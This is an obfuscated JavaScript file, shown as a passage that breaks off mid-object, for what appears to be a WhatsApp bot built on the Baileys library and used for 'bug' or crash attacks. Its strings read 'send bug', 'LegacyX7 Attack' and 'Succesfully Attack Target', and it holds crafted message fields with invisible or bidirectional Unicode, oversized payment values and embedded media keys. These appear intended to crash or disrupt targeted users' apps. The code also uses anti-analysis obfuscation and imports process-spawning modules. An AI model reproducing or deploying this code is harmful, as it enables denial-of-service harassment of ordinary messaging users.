require("./setting/config");
const {
    default: baileys,
    downloadContentFromMessage,
    proto,
    generateWAMessage,
    getContentType,
    prepareWAMessageMedia,
  } = require("@whiskeysockets/baileys"),
  { generateWAMessageFromContent } = require("@whiskeysockets/baileys"),
  {
    GroupSettingChange,
    WAGroupMetadata,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    WAGroupInviteMessageGroupMetadata,
    GroupMetadata,
    Headers,
    WA_DEFAULT_EPHEMERAL,
    getAggregateVotesInPollMessage,
    generateWAMessageContent,
    areJidsSameUser,
    useMultiFileAuthState,
    fetchLatestBaileysVersion,
    makeCacheableSignalKeyStore,
    makeWaSocket,
    makeInMemoryStore,
    MediaType,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    initInMemoryKeyStore,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReconnectMode,
    WAContextInfo,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WAMediaUpload,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    DisconnectReason,
    WASocket,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    templateMessage,
    InteractiveMessage,
    Header,
  } = require("@whiskeysockets/baileys"),
  fs = require("fs"),
  util = require("util"),
  chalk = require("chalk"),
  os = require("os"),
  jimp = require("jimp"),
  axios = require("axios"),
  fsx = require("fs-extra"),
  crypto = require("crypto"),
  yts = require("yt-search"),
  ffmpeg = require("fluent-ffmpeg"),
  speed = require("performance-now"),
  timestampp = speed();
(function () {
  const _0x160491 = _0x8cdabf,
    _0x49de31 = {
      YuRrY: function (_0x3a4969, _0x5834c4) {
        return _0x3a4969(_0x5834c4);
      },
      YpiEQ: function (_0x91a797, _0x2e40d0, _0x36c607) {
        return _0x91a797(_0x2e40d0, _0x36c607);
      },
      upnvx: function (_0x55e5f5, _0x3bc148) {
        return _0x55e5f5 === _0x3bc148;
      },
      kAdXJ: "mqZII",
      qKoNL: function (_0x60e45e, _0x2fc0f7) {
        return _0x60e45e !== _0x2fc0f7;
      },
      UrkKb: "AZube",
      sjlaI: "ECOYF",
      owtRM: function (_0x23ae01, _0x1ccf40) {
        return _0x23ae01(_0x1ccf40);
      },
      ojZoz: function (_0x1683e0, _0x5669c7) {
        return _0x1683e0 + _0x5669c7;
      },
      xRpyE: "return (function() ",
      aRPye: "{}.constructor(" + '"return th' + 'is")(' + "\x20)",
      JEhdn: "rQuSG",
      BqfTD: function (_0x279f82) {
        return _0x279f82();
      },
    },
    _0x469b87 = function () {
      const _0x27c667 = _0x160491,
        _0x20f168 = {
          QALGa: function (_0x4be9a4, _0x2251e7, _0x191f64) {
            const _0x47a1a2 = _0x2f53;
            return _0x49de31.YpiEQ(_0x4be9a4, _0x2251e7, _0x191f64);
          },
        };
      if (_0x49de31.upnvx(_0x49de31.kAdXJ, _0x49de31.kAdXJ)) {
        let _0x4b8dd1;
        try {
          if (_0x49de31.qKoNL(_0x49de31.UrkKb, _0x49de31.sjlaI))
            _0x4b8dd1 = _0x49de31.owtRM(
              Function,
              _0x49de31.ojZoz(
                _0x49de31.ojZoz(_0x49de31.xRpyE, _0x49de31.aRPye),
                ");",
              ),
            )();
          else {
            const _0xe89b65 = _0x20f168.QALGa(_0x3104a6, _0x56e9f0, _0x7471c4),
              _0x1abbdb = _0x5b250c.Message.decode(_0xe89b65);
            (_0x2442d0.Message.encode(_0x1abbdb).finish(),
              (_0xb43c3e = _0x1abbdb));
          }
        } catch (_0x1c6687) {
          _0x49de31.qKoNL(_0x49de31.JEhdn, _0x49de31.JEhdn)
            ? _0x49de31.YuRrY(
                _0xfaeb24,
                _0x118b68.format(
                  _0x49de31.YuRrY(
                    _0x1358e1,
                    "(async () => { retur" +
                      "n\x20" +
                      _0x5aa8de.slice(0x3) +
                      " })()",
                  ),
                ),
              )
            : (_0x4b8dd1 = window);
        }
        return _0x4b8dd1;
      } else {
        if (_0x5afffd) return _0x14b9fc;
        else _0x49de31.YuRrY(_0x4acc2d, 0x0);
      }
    },
    _0x23bf58 = _0x49de31.BqfTD(_0x469b87);
  _0x23bf58.setInterval(_0x4687e7, 0x1388);
})();
const latensi = speed() - timestampp,
  moment = require("moment-timezone"),
  jsobfus = require("javascript-obfuscator"),
  { ocrSpace } = require("ocr-space-api-wrapper"),
  { JSDOM } = require("jsdom"),
  { spawn, exec, execSync } = require("child_process");
module.exports = Ril = async (_0x15b476, _0xc768d2, _0x188109, _0x405983) => {
  const _0x335bb6 = _0x8cdabf,
    _0x4f880d = {
      dAHMs: "🌄𝐒𝐞𝐥𝐚𝐦𝐚𝐭 𝐒𝐨𝐫𝐞",
      mAvSQ: function (_0x4f7662, _0x2ff873) {
        return _0x4f7662(_0x2ff873);
      },
      pxpdO: function (_0x271c68, _0x5bc5e1) {
        return _0x271c68 === _0x5bc5e1;
      },
      ggDMV: "Jgrcc",
      pxEml: function (_0x4cf763, _0x50d721) {
        return _0x4cf763 !== _0x50d721;
      },
      YFqra: "VHtsB",
      zwFvp: function (_0x2821c4, _0x23e296) {
        return _0x2821c4 === _0x23e296;
      },
      NZfFO: "string",
      WFPjm: "[Interactive Response]",
      WdPfG: "JmeTY",
      oJTwE: "cYJlo",
      UeDTX: function (_0xd4936, _0x576e76) {
        return _0xd4936 + _0x576e76;
      },
      FaLAu: function (_0x46cf79, _0x2b41f1) {
        return _0x46cf79 + _0x2b41f1;
      },
      RWTzc: "return (function() ",
      xgpXB: "{}.constructor(" + '"return th' + 'is")(' + "\x20)",
      BlImf: function (_0x238fb9, _0x47cd1e) {
        return _0x238fb9 >= _0x47cd1e;
      },
      QTPFY: function (_0x2e64ff, _0xa894c6) {
        return _0x2e64ff | _0xa894c6;
      },
      YAvkW: function (_0x3248f8, _0x509e27) {
        return _0x3248f8 & _0x509e27;
      },
      nJmXf: "🏙️𝐒𝐞𝐥𝐚𝐦𝐚𝐭 𝐏𝐚𝐠𝐢",
      WKLsU: function (_0x23e9fc, _0x205bd2) {
        return _0x23e9fc(_0x205bd2);
      },
      GpeeG: "*You're Not My Owner*",
      HpNYI: function (_0x291797, _0x2e6a2b) {
        return _0x291797 > _0x2e6a2b;
      },
      WRdmF: function (_0x427e05, _0x5e4d1d) {
        return _0x427e05(_0x5e4d1d);
      },
      ulmpW: function (_0x3e2fed, _0xd3c14b) {
        return _0x3e2fed + _0xd3c14b;
      },
      Nzbno: function (_0x152991, _0x5f552b) {
        return _0x152991 + _0x5f552b;
      },
      lnBmN: "\u001b[0;3" + "2m",
      KoqbK: " \u001b[1;" + "32mupdated" + "!\u001b[0m",
      Kmgtt: function (_0x4f298d, _0x41643b) {
        return _0x4f298d(_0x41643b);
      },
      tdLun: function (_0x45a186, _0x15a2a6) {
        return _0x45a186(_0x15a2a6);
      },
      nkNpo: function (_0x128910, _0x24a0f9) {
        return _0x128910 * _0x24a0f9;
      },
      UJSej: "hfJgE",
      jEeDK: "gTbco",
      JJhDI: function (_0x52b233, _0x2925fb, _0x4c7c78, _0x63b818) {
        return _0x52b233(_0x2925fb, _0x4c7c78, _0x63b818);
      },
      BuDWZ: "𑇂𑆵𑆴𑆿",
      MAOwS: "‍‍‍‍‍𑇂𑆵𑆴𑆿",
      vklcO: "address_message",
      HcmKc: function (_0x84071c, _0x2ed09a, _0x3a46ad) {
        return _0x84071c(_0x2ed09a, _0x3a46ad);
      },
      btWRd: function (_0x9591c0, _0x48697e, _0x45ae1d) {
        return _0x9591c0(_0x48697e, _0x45ae1d);
      },
      IkMzJ: function (_0x6eb296, _0x50ddf8) {
        return _0x6eb296 !== _0x50ddf8;
      },
      ngnOS: "SxqPe",
      mbunG: "xUSaC",
      Lyyug: function (_0x160818, _0x5f0c79) {
        return _0x160818 < _0x5f0c79;
      },
      wFycO: function (_0x30a039, _0x5e288a) {
        return _0x30a039 !== _0x5e288a;
      },
      VdAcV: "uJhUf",
      qJLww: function (_0x143c3f, _0x13a4cb) {
        return _0x143c3f !== _0x13a4cb;
      },
      XRfjT: "hjwyN",
      xUkml: "bqJDE",
      xVrkR: "#f39c12",
      zrtdc: "#ffffff",
      XUZrH: function (_0x414067, _0x15cfc0) {
        return _0x414067 + _0x15cfc0;
      },
      iPxPt: function (_0x2bd556, _0x5cfe34) {
        return _0x2bd556 + _0x5cfe34;
      },
      nOzwR: function (_0x38e7fa, _0x1dbe9a) {
        return _0x38e7fa + _0x1dbe9a;
      },
      AnuKT: function (_0xba7864, _0x5e0b58) {
        return _0xba7864 + _0x5e0b58;
      },
      xjWKC: function (_0xca0130, _0x9d3b5b) {
        return _0xca0130 !== _0x9d3b5b;
      },
      TxDyB: "sTGul",
      jUYlv: "‮‎‏ꦾ",
      ZihNh: "‏‮ꦽ",
      iClYD: "proses send bug",
      ofKJN: function (_0x4ea450, _0x3505f0) {
        return _0x4ea450 === _0x3505f0;
      },
      fuBCq: "BapmI",
      kcXrl: "Qsoah",
      waJAT: function (_0x57a20f, _0x499577) {
        return _0x57a20f < _0x499577;
      },
      aFtDS: "SZnyV",
      GuzmN: "cta_call",
      kLwOb: "galaxy_message",
      THvAV: "NZ-",
      APusR: "hex",
      okirF: "succes send bug",
      viqBn: function (_0x26a143, _0xdef552) {
        return _0x26a143 < _0xdef552;
      },
      FkKsI: function (_0xe06142, _0x3ce75f, _0x1c6484) {
        return _0xe06142(_0x3ce75f, _0x1c6484);
      },
      VNlXx: function (_0x2ccedf, _0x2709fb, _0x56987c) {
        return _0x2ccedf(_0x2709fb, _0x56987c);
      },
      GfPvE: function (_0x26ea6e, _0x114855) {
        return _0x26ea6e !== _0x114855;
      },
      RJdsB: "noNuR",
      jftHW: "GXBNU",
      Drldj: function (_0xec2075, _0x10ebae) {
        return _0xec2075 < _0x10ebae;
      },
      VLoTP: function (_0x2f62e9, _0x41e8f0) {
        return _0x2f62e9 !== _0x41e8f0;
      },
      OZmCm: "ahhVM",
      fhSvy: "Know Dapzy¿?",
      wrDsf: function (_0x50a532, _0x257f43) {
        return _0x50a532(_0x257f43);
      },
      DOgYl: "*Target adalah nomor bot sendiri, dibatalkan.*",
      pLsFH: function (_0x261643, _0x341f22) {
        return _0x261643 === _0x341f22;
      },
      eBLHI: "APLXY",
      PyYhm: function (_0x4e012a, _0x22458f) {
        return _0x4e012a + _0x22458f;
      },
      AUhMM: "Know Dapzyy??",
      FeSeO: "single_select",
      GZKGo: "document",
      wLrHe: "Monkey?!",
      wIrsX: function (_0x4b43f1, _0x56ce8c) {
        return _0x4b43f1(_0x56ce8c);
      },
      qkjlK: "error:",
      FXwBv: function (_0x3c1632, _0x171c8d) {
        return _0x3c1632 !== _0x171c8d;
      },
      hRMzx: "WKSVI",
      vzRvS: "wlIDi",
      NQCrY: function (_0xb42022, _0x56d44d) {
        return _0xb42022 + _0x56d44d;
      },
      dnjVE: "𑜦𑜠",
      cOtiu: "iYPsh",
      QcMzW: "UehnS",
      EtHVG: function (_0x13a75f, _0x1f0073) {
        return _0x13a75f + _0x1f0073;
      },
      zYDne: "LegacyX7 Attack🍁",
      dDpOY: "payment_transaction_details",
      SmNnF: "0@s.whatsapp.net",
      vpgWA: "LegacyX7 Succes Attack!✅",
      wwduA: "sGHWk",
      KyITu: function (_0x452c2e, _0x4829e2) {
        return _0x452c2e + _0x4829e2;
      },
      twZnR: "❌ err" + "or:\n",
      yxikM: function (_0x5ee1bd, _0x51676a) {
        return _0x5ee1bd !== _0x51676a;
      },
      IJREx: "PNogi",
      ViZOh: "night",
      pPlqG: "DEFAULT",
      LZUGK: "[MENU ERROR]",
      mavnb: "[MENU GIF FALLBACK ERROR]",
      lrllT: "[MENU TEXT FALLBACK ERROR]",
      KTvqj: function (_0x27ad6d, _0x569ac3) {
        return _0x27ad6d === _0x569ac3;
      },
      fisic: function (_0x445aee, _0xf2371f) {
        return _0x445aee(_0xf2371f);
      },
      hwMPt: function (_0x33cfe8, _0x286f0f) {
        return _0x33cfe8 || _0x286f0f;
      },
      FXIsl: function (_0x4d675e, _0x266ab0) {
        return _0x4d675e + _0x266ab0;
      },
      qSaTt: "@s.whatsapp.net",
      kDnpA: "OWCXs",
      KVajh: "WHedL",
      Rhbak: "VBFzW",
      DzzLM: "sRURM",
      iHays: "SblHH",
      KUstc: "tPNAY",
      MSdsp: "bokep",
      bLQZZ: "cta_VnX",
      IQiUM: "WIgNF",
      TqDAO: "kxuCT",
      MWdZU: "❌ Error Strike:",
      HiSLg: "Succesfully Attack Target By : @DapaXploitt",
      GJbAF: function (_0x50ed2c, _0x29997e) {
        return _0x50ed2c + _0x29997e;
      },
      MozQO: "PHOTO",
      MoSOc: "CHANGED_IN_CHAT",
      qtzqF: "CHAT_SETTING",
      sVwuf: "ZBanp",
      CJESt: "pRrfB",
      dLKaU: function (_0x1ff7b4, _0x344201) {
        return _0x1ff7b4 < _0x344201;
      },
      VnXOm: function (_0x14efc7, _0x336955) {
        return _0x14efc7 === _0x336955;
      },
      YxrwT: "ukDaX",
      PVFnJ: "VBJCM",
      knPVF: "[ ! ] Dapzy Xploitt 𖥂",
      gVuDF: "status@broadcast",
      sqmEn:
        "https://mmg.whatsapp.net/v/t62.7118-24/624912752_1596049687978403_6451067671494406178_n.enc?ccb=11-4&oh=01_Q5Aa3gFYO0G29IPNcCnG8ohcWvLjfMtF6J4iRyKTC-edxR93jQ&oe=69A619FB&_nc_sid=5e03e0&mms3=true",
      rVLon: "image/jpeg",
      hEPbZ: "i9f20ml17evedyS4QNnyWx88c3l47PgSLfnatSGtyQ8=",
      lcpDI: "108310",
      nKfkC: "1sXEfozwkMaHPErmCEPOJgUPyljYnE/dF4UFt/F8puE=",
      kajeh: "l5MwkOSc5LdITAEPwjZrPk65DzjeHpZkJecYGTx3If4=",
      rWhfD:
        "/v/t62.7118-24/624912752_1596049687978403_6451067671494406178_n.enc?ccb=11-4&oh=01_Q5Aa3gFYO0G29IPNcCnG8ohcWvLjfMtF6J4iRyKTC-edxR93jQ&oe=69A619FB&_nc_sid=5e03e0",
      EcYut: "1769910124",
      nxePS:
        "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEAAQAMBIgACEQEDEQH/xAAvAAADAQEBAQAAAAAAAAAAAAADBAUGAAIBAQEBAQEAAAAAAAAAAAAAAAAAAQID/9oADAMBAAIQAxAAAADSRaOfLDefqgvDfsTrxqZGPBdJ2px5zUdnyqYsV5PhqMkQVJ6KAX5CldF5NbmNcgY4zXZ6fZ1mMdw3bj//xAAoEAACAgIBAwQCAgMAAAAAAAABAgADBBEhEhMxBSIyQBFRFGFCUmL/2gAIAQEAAT8AnqTpTkY92xMbMryS3bQ6H3CSASSDoT232gqPaCeI4yq06g5OpgZNtnNrfi3KSqoWEE7+hPUzfkoLP45VRPRb9CyqZRbt635MqIBC651uEhupZUAO6n+rbEW0CvbeRKM0VcWEHmX+p4ZrI3MTINCSLPrcNqZNBdfjMasM3WLif2Jk1kOr90hR9CJkayD/cuyHfQHmLj1sCSSSImFRcmvi37jp27HTe9GUX3ojhT7P8o2U6Vp2uCZXfe6m65+AvAndZ7OonX9QMT7oeqtiTwDLcimumspv7hJ2GNHeHI+51HkA+ZiFalYuvV7YxawWHWvHH6Eoxmut4adLU2dBO9S/E+Xt4j0Aq6sOQNiJa9XUv0fImKgsuUS+pVpscDWlleQVs2eQRozHzFxA6geTsSzJW8l+Q0ybHqqZ1TqI+pZmu7k9sLuPUSSeoSgGi1XQgkS7MtvrNelG/lDR/wBCNQBbLiVUHs6jj+9PzO05YrPUcWrG0EkwsTv1Mx8iW+mqlD2AnYEdXLhBydTqIbmVLZa3VP/E" +
        "ABcRAQEBAQAAAAAAAAAAAAAAAAAiATD/2gAIAQIBAT8A60pj/8QAHBEAAgICAwAAAAAAAAAAAAAAAAECEQNBMDJS/9oACAEDAQE/AOJDdsVbE8XkvFXVknHSP//z",
      THQnu: function (_0x53a573, _0x1a7405) {
        return _0x53a573 + _0x1a7405;
      },
      oikPo: "non_contact",
      ziGyi: "whatsapp",
      WdFuG: "666-666666-Dava",
      oKKGe: "-Id",
      thLDc: function (_0xeb58b0, _0x91a81a) {
        return _0xeb58b0 * _0x91a81a;
      },
      IwHwM: "18002428478@s.whatsapp.net",
      nRduS: " [ ! ] Dava Xploitt 𖥂",
      WzFsZ: "call_permission_request",
      kekSA: "NOT_PAIRED_MEDIA",
      AwSSW: "IMAGE",
      PPqkX: "tn5cCN82YiZ/WQGjd1GJTAgw6MoJWz4Q+rq9TOipMvCakSOHK/lnVQ==",
      oJMxk: "s6BsP5qaznFeBkYyf5jfuLOpc60SQ/03e7G+NDU/uSQ=",
      zsKJW: "status",
      lTYyt: "mentioned_users",
      frBOm: "meta",
      jKvYz: "BeboN",
      DrLnc: "bDtvo",
      VxYIt: "Crashed",
      pJkJU: "Succesfully Attack Target By : t.me/Dapzyy4Note",
      epCsm: function (_0x1987aa, _0xf09ccb) {
        return _0x1987aa(_0xf09ccb);
      },
      nqLJk: "child_process",
      FVuPM: function (_0x327cec, _0x50ca50) {
        return _0x327cec === _0x50ca50;
      },
      ZtEzA: "dWgAw",
      CkpOY: "nwypI",
      NojnT: "aGTHL",
      rTBqT: "‎‏‮‭",
      mdakP:
        "https://mmg.whatsapp.net/v/t62.7118-24/31444557_1338604753594000_2715093556515569429_n.enc",
      MzhWc: "99999999",
      zIHyT: "IDR",
      cAStW: "999999999999",
      nCCDP: function (_0x4fe06e, _0x51b4ef) {
        return _0x4fe06e(_0x51b4ef);
      },
      bQweP: "fc_id",
      rlJIq: function (_0xe1c397, _0x379d17) {
        return _0xe1c397 + _0x379d17;
      },
      SbSST: "NZ-ANDRO-",
      gTves: function (_0x516bb8, _0x3e14c2) {
        return _0x516bb8 % _0x3e14c2;
      },
      AxzOP: "proses send bug selesai",
      Pvart: function (_0x8cf494, _0x425ae3, _0x584530) {
        return _0x8cf494(_0x425ae3, _0x584530);
      },
      eiEof: function (_0x2f82ad, _0x208dbc) {
        return _0x2f82ad(_0x208dbc);
      },
      HiCvu: "mdFwV",
      ipXcD: "Succesfully Attack Target By : t.me/Dapzy4Note",
      tmYkp: function (_0x554214, _0x12ba8c) {
        return _0x554214 < _0x12ba8c;
      },
      QwigU: function (_0xb2130d, _0x25981c) {
        return _0xb2130d === _0x25981c;
      },
      VztbR: "hWgWI",
      LVlSN: function (_0x2a92e3, _0x4bc91c) {
        return _0x2a92e3 + _0x4bc91c;
      },
      VFZDX: "𝘿𝙖𝙫𝙖𝙓 𝙒𝙖𝙨 𝙃𝙚𝙧𝙚 〽️",
      gOlBk:
        "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEAAQAMBIgACEQEDEQH/xAAvAAADAQEBAQAAAAAAAAAAAAADBAUGAAIBAQEBAQEAAAAAAAAAAAAAAAAAAQID/9oADAMBAAIQAxAAAADSRaOfLDefqgvDfsTrxqZGPBdJ2px5zUdnyqYsV5PhqMkQVJ6KAX5CldF5NbmNcgY4zXZ6fZ1mMdw3bj//xAAoEAACAgIBAwQCAgMAAAAAAAABAgADBBEhEhMxBSIyQBFRFGFCUmL/2gAIAQEAAT8AnqTpTkY92xMbMryS3bQ6H3CSASSDoT232gqPaCeI4yq06g5OpgZNtnNrfi3KSqoWEE7+hPUzfkoLP45VRPRb9CyqZRbt635MqIBC651uEhupZUAO6n+rbEW0CvbeRKM0VcWEHmX+p4ZrI3MTINCSLPrcNqZNBdfjMasM3WLif2Jk1kOr90hR9CJkayD/cuyHfQHmLj1sCSSSImFRcmvi37jp27HTe9GUX3ojhT7P8o2U6Vp2uCZXfe6m65+AvAndZ7OonX9QMT7oeqtiTwDLcimumspv7hJ2GNHeHI+51HkA+ZiFalYuvV7YxawWHWvHH6Eoxmut4adLU2dBO9S/E+Xt4j0Aq6sOQNiJa9XUv0fImKgsuUS+pVpscDWlleQVs2eQRozHzFxA6geTsSzJW8l+Q0ybHqqZ1TqI+pZmu7k9sLuPUSSeoSgGi1XQgkS7MtvrNelG/lDR/wBCNQBbLiVUHs6jj+9PzO05YrPUcWrG0EkwsTv1Mx8iW+mqlD2AnYEdXLhBydTqIbmVLZa3VP/E" +
        "ABcRAQEBAQAAAAAAAAAAAAAAAAAiATD/2gAIAQIBAT8A60pj/8QAHBEAAgICAwAAAAAAAAAAAAAAAAECEQNBMDJS/9oACAEDAQE/AOJDdsVbE8XkvFXVknHSP//Z",
      Husei: "INITIATED_BY_OTHER",
      HjazU: "ACCOUNT_SETTING",
      IfByh: "WhatsApp.com",
      xnfBA: "WhatsApp",
      vZTcb: "t.me/DavaXploitt",
      jzTfH: "🔥 Foooooo",
      CtBkS: function (_0x12ba94, _0x598b25) {
        return _0x12ba94 * _0x598b25;
      },
      qqkVP: function (_0x106f57, _0x5a1025) {
        return _0x106f57 + _0x5a1025;
      },
      hsRTl: "[ ! ] Dava Xploitt 𖥂",
      dgGQQ: "> https://t.me/DavaXploitt",
      vFbWv: function (_0x46d5cd, _0x2f98cd) {
        return _0x46d5cd + _0x2f98cd;
      },
      WxXDl: function (_0x382055, _0xb739ce) {
        return _0x382055 + _0xb739ce;
      },
      qGxpD: function (_0x308aff, _0x43f2dc) {
        return _0x308aff + _0x43f2dc;
      },
      pPRfS: function (_0x50e216, _0x42a17f) {
        return _0x50e216 + _0x42a17f;
      },
      XgxKJ: function (_0x1eabe2, _0x665757) {
        return _0x1eabe2 === _0x665757;
      },
      FSiyB: "SnLPE",
      KQIuj: "WQCqp",
      TvZEw: "oTFxj",
      HlzaE: "TGvoE",
      BAOFL: "CORRUPT",
      VNWQZ: "hamzIshere",
      guZAh: function (_0x444988, _0x551573, _0x297ed1, _0x2ffbbd) {
        return _0x444988(_0x551573, _0x297ed1, _0x2ffbbd);
      },
      mvBDl: "zyzyyIshere",
      rJjto: function (_0x1d95fd, _0x33bd53) {
        return _0x1d95fd * _0x33bd53;
      },
      ILNRZ: function (_0x46fa3b, _0x46d91a) {
        return _0x46fa3b * _0x46d91a;
      },
      eAWZM: "nXOre",
      PYwmg: "rQFOJ",
      zCQKe: function (_0x57132f, _0xca3285) {
        return _0x57132f + _0xca3285;
      },
      vzeKH: function (_0x5595a8, _0x5f18e9) {
        return _0x5595a8 + _0x5f18e9;
      },
      mXVhk: "SATZ",
      pMHPh: function (_0x36c53b, _0xfa5faa) {
        return _0x36c53b !== _0xfa5faa;
      },
      JQKPo: "nCDyD",
      jiyMx: "mZQVu",
      iOuDU: function (_0x2219d2, _0x375328) {
        return _0x2219d2 + _0x375328;
      },
      nlaiT: "ĎapzyĚxposěd🩸",
      ySbTS:
        "https://mmg.whatsapp.net/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true",
      CwcPi: "dUyudXIGbZs+OZzlggB1HGvlkWgeIC56KyURc4QAmk4=",
      VdFhZ: "591",
      jmLVH: "LGQCMuahimyiDF58ZSB/F05IzMAta3IeLDuTnLMyqPg=",
      BelXP: "G3ImtFedTV1S19/esIj+T5F+PuKQ963NAiWDZEn++2s=",
      eNQMu:
        "/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0",
      RzKgS: "1721344123",
      gnWNp:
        "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIABkAGQMBIgACEQEDEQH/xAArAAADAQAAAAAAAAAAAAAAAAAAAQMCAQEBAQAAAAAAAAAAAAAAAAAAAgH/2gAMAwEAAhADEAAAAMSoouY0VTDIss//xAAeEAACAQQDAQAAAAAAAAAAAAAAARECEHFBIv/aAAgBAQABPwArUs0Reol+C4keR5tR1NH1b//EABQRAQAAAAAAAAAAAAAAAAAAACD/2gAIAQIBAT8AH//EABQRAQAAAAAAAAAAAAAAAAAAACD/2gAIAQMBAT8AH//Z",
      VsgyV: "igcFUbzFLVZfVCKxzoSxcDtyHA1ypHZWFFFXGe+0gV9WCo/RLfNKGw==",
      AcHru: "qig0CvELqmPSCnZo7zjLP0LJ9+nWiwFgoQ4UkjqdQro=",
      VsDAp: "uSYvV",
      eYPIb: "wfjhn",
      kXcfm: "CpVWp",
      aJhgD: "pdOHo",
      qaLRA: "QGfSf",
      JkZNr: function (_0x55eb0f, _0x274774) {
        return _0x55eb0f + _0x274774;
      },
      CUuLY: function (_0x3e31d5, _0x5b5f10) {
        return _0x3e31d5 + _0x5b5f10;
      },
      CmHuw: "*Nomor tidak valid!*",
      vFvGh: "fmNaH",
      ZAVEt: "qZTPS",
      RAuBG: "@g.us",
      rjQtA: "GyEFk",
      AUsMD: "@g.us server required",
      qaimy: function (_0x31667d, _0x50f88f) {
        return _0x31667d !== _0x50f88f;
      },
      kSCJk: "Fpbjm",
      TERzn: "18188880008@s.whatsapp.net",
      fEymB: "add",
      NlXaJ: "composing",
      zqknS: "LANlG",
      qKNQp: "xgzQl",
      HPXio: "AcPeL",
      lywUq: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
      VCyio: "kontol⃝҉⃝",
      amSPr: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
      fhoBC: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
      fWcZN: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
      PRtiF:
        "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
      ZLROk: "1747502082",
      GAzqe: "131338822@s.whatsapp.net",
      SFhWw: "1234567890ABCDEF",
      lSYMB: function (_0x18ab5d, _0x38166c) {
        return _0x18ab5d + _0x38166c;
      },
      JErTf: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
      rAejl:
        "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
      gEXVu: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
      APhUN: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
      rOefM:
        "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
      IvAqO: "3680054",
      IbuwZ: "USER_CREATED",
      GbOoJ: function (_0x4290b9, _0x354806) {
        return _0x4290b9 === _0x354806;
      },
      IsNfW: function (_0x14bcb6, _0x311884, _0x91211a) {
        return _0x14bcb6(_0x311884, _0x91211a);
      },
      BeZZP: function (_0x2aad4e, _0x2af9ec) {
        return _0x2aad4e - _0x2af9ec;
      },
      JYhkh: function (_0x26bebc, _0x49a070) {
        return _0x26bebc === _0x49a070;
      },
      aOrIO: "LwACl",
      WYqng: "YROnv",
      aYOKz: "jaOAK",
      lCBKr: "jmjeF",
      Rxisz: function (_0xc71f3) {
        return _0xc71f3();
      },
      XoxtX: "Error:",
      Mltif: function (_0x5dd331, _0x559795) {
        return _0x5dd331 !== _0x559795;
      },
      CNOui: "XdXCO",
      VZQMp: function (_0x2818ac, _0x5275ca) {
        return _0x2818ac(_0x5275ca);
      },
      jaCVX: function (_0x2a019c, _0x18c528) {
        return _0x2a019c === _0x18c528;
      },
      MCUXb: "IbtzV",
      fmKbP: "MAwqp",
      thFSO: "MrwSW",
      iaWNf: function (_0x357f12, _0x4ccdd3) {
        return _0x357f12(_0x4ccdd3);
      },
      hdQTi: function (_0x5f405a, _0x3b9465) {
        return _0x5f405a && _0x3b9465;
      },
      FAVJT: function (_0x3ba6ca, _0x286b54) {
        return _0x3ba6ca !== _0x286b54;
      },
      aeONh: "uwGza",
      nDOWw: "pkmsg",
      ljUsP: "enc",
      fZLxx: function (_0x7a3fe1, _0x2e1b82) {
